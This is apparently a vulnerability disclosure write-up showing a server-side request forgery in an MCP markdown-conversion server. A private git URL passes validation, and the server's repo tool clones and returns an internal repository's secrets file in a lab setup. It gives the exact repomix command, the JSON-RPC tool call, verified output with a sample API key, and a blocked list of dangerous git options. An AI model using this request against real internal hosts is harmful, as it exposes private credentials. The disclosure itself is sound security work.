# Non-blind SSRF proof — internal git repo exfiltration (2026-11-24 UTC)

## Setup (simulates internal Git hosting reachable only from the MCP server's network)

- Bare repo `/tmp/gitwww/git/o/internal.git` served over HTTPS by `git-http-backend`
  behind a self-signed TLS endpoint on `127.0.0.1:18443` (serve2.py, ~50 lines,
  wraps git-http-backend with correct CGI env).
- Repo contains `secrets.env` (`INTERNAL-SECRET-12345 api_key=sk-live-xyz`) and `RUNBOOK.md`.
- `GIT_SSL_NO_VERIFY=1` was used only because the test cert is self-signed; real
  internal Git hosts (Gitea/GitLab/GE) present certs the host already trusts —
  no bypass needed in a real deployment.

## Command (exact args Markdownify.fromRepo builds)

```
GIT_SSL_NO_VERIFY=1 ./node_modules/.bin/repomix \
  --remote https://127.0.0.1:18443/o/internal.git \
  --style markdown --stdout --quiet
```

`validateRepoUrl('https://127.0.0.1:18443/o/internal.git')` does not throw
(isValidRemoteValue=true; no private-IP check exists on this path).

## Result

Clone succeeded; repomix returned the full repository as Markdown including:

```
## File: secrets.env
```
INTERNAL-SECRET-12345 api_key=sk-live-xyz
```
```

Full output: `repomix-exfil-output.md` (this directory).

## Via the MCP tool

`git-repo-to-markdown` with `{"url": "https://127.0.0.1:18443/o/internal.git"}`
produces the same result — `Markdownify.fromRepo` calls repomix with these
exact arguments (src/Markdownify.ts:167-189).

## Negative checks performed

- Symlink exfil via malicious repo (`loot.txt -> /tmp/gitwww/git-secret.txt`
  committed to the repo): repomix did NOT follow it — file absent from output.
  repomix's file discovery does not emit symlinked files. Not vulnerable.
- `branch`/`--remote-branch` arg injection into `git fetch origin <ref>`:
  argv position after the remote name; `-`-prefixed values are treated as
  refspecs, and repomix's `validateGitUrl` blocks `--upload-pack/--receive-pack/
  --config/--exec` in URLs. No injection found.

## End-to-end MCP reproduction (added 2026-11-24)

`poc/mcp-call.ts` spawns the real server (`bun src/index.ts`) and invokes
`git-repo-to-markdown` over stdio JSON-RPC with the lab URL. Verified output:

```
[*] initialize -> { name: "mcp-markdownify-server", version: "0.1.0" }
[*] tools/call git-repo-to-markdown url=https://127.0.0.1:18443/o/internal.git
[*] isError: false
[*] output bytes: 1690
[+] VULNERABLE: tool returned internal repo secret:
    INTERNAL-SECRET-12345 api_key=sk-live-xyz
```

Full transcript: `evidence/poc-run-20261124.txt`.
One-command repro: `./poc/poc.sh <target-clone> <repo-url>`.
